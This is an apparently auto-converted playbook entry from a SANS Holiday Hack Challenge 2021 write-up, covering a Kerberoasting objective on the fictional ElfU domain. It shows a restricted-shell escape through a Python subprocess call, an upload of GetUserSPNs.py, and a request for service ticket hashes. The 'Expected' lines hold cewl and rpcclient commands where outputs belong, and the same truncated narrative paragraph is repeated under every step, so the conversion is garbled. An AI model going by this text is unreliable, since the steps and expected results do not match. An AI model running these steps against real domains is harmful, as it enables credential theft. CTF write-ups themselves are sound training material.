---
id: challenge-objective-8-kerberoasting-on-an-open-fire-b2dabc
name: OBJECTIVE 8 - Kerberoasting on an Open Fire
description: Obtain the secret sleigh research document from a host on the Elf University domain. What is the first secret ingredient Santa urges each elf and reindeer to consider for a wonderful holiday season? Start by registering as a student on the ElfU Portal. Find Eve Snowshoes in Santa's office for hints..
category: misc
triggers: [objective 8 - kerberoasting on an open fire, networking, sans holiday hack challenge 2021, objective, kerberoasting, open, fire]
tools: [nmap, python, file, hashcat, smbclient]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: beta-j-sans-holiday-hack-challenge-2021-4716c0fde4b5
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket, bloodhound]
---
# OBJECTIVE 8 - Kerberoasting on an Open Fire

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `beta-j-sans-holiday-hack-challenge-2021-4716c0fde4b5.json` (`TECH-5D70510D8E8D643B`)
**Source validation:** `imported`

## When to use

- OBJECTIVE 8 - Kerberoasting on an Open Fire
- networking
- SANS Holiday Hack Challenge 2021

## Steps

### 1. PROCEDURE :

We start off this one by registering at the elfu registration portal and we are given a username, password and server address and instructed to ssh to it on port 2222. We are then met by a menu screen which only accepts 1 or e as keyboard inputs. 1 brings up a list of grades and e exits the program any other keypress doesn’t appear to do anything. After hours and hours and hours of trying different combinations, I discovered that Ctrl+D exits to a Python prompt – well I wish I’d tried that earli

```python
>>> import subprocess
>>> out, err = subprocess.Popen(['bash', '-l'], env={}).communicate()
```

**Expected:** $ cewl -m 7 -w custom_wordlist.txt –with-numbers https://register.elfu.org/register ... $ rpcclient -U elfu_svc {target_ip} -c netshareenum

### 2. PROCEDURE : (command 2)

We start off this one by registering at the elfu registration portal and we are given a username, password and server address and instructed to ssh to it on port 2222. We are then met by a menu screen which only accepts 1 or e as keyboard inputs. 1 brings up a list of grades and e exits the program any other keypress doesn’t appear to do anything. After hours and hours and hours of trying different combinations, I discovered that Ctrl+D exits to a Python prompt – well I wish I’d tried that earli

```python
> Scp -P 2222 GetUserSPNs.py username@grades.elfu.org:
```

**Expected:** $ cewl -m 7 -w custom_wordlist.txt –with-numbers https://register.elfu.org/register ... $ rpcclient -U elfu_svc {target_ip} -c netshareenum

### 3. PROCEDURE : (command 3)

We start off this one by registering at the elfu registration portal and we are given a username, password and server address and instructed to ssh to it on port 2222. We are then met by a menu screen which only accepts 1 or e as keyboard inputs. 1 brings up a list of grades and e exits the program any other keypress doesn’t appear to do anything. After hours and hours and hours of trying different combinations, I discovered that Ctrl+D exits to a Python prompt – well I wish I’d tried that earli

```bash
Python3 GetUserSPNs.py -outputfile spns.txt -dc-ip {target_ip} elfu.local/username:'Password!' -request
```

**Expected:** $ cewl -m 7 -w custom_wordlist.txt –with-numbers https://register.elfu.org/register ... $ rpcclient -U elfu_svc {target_ip} -c netshareenum

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
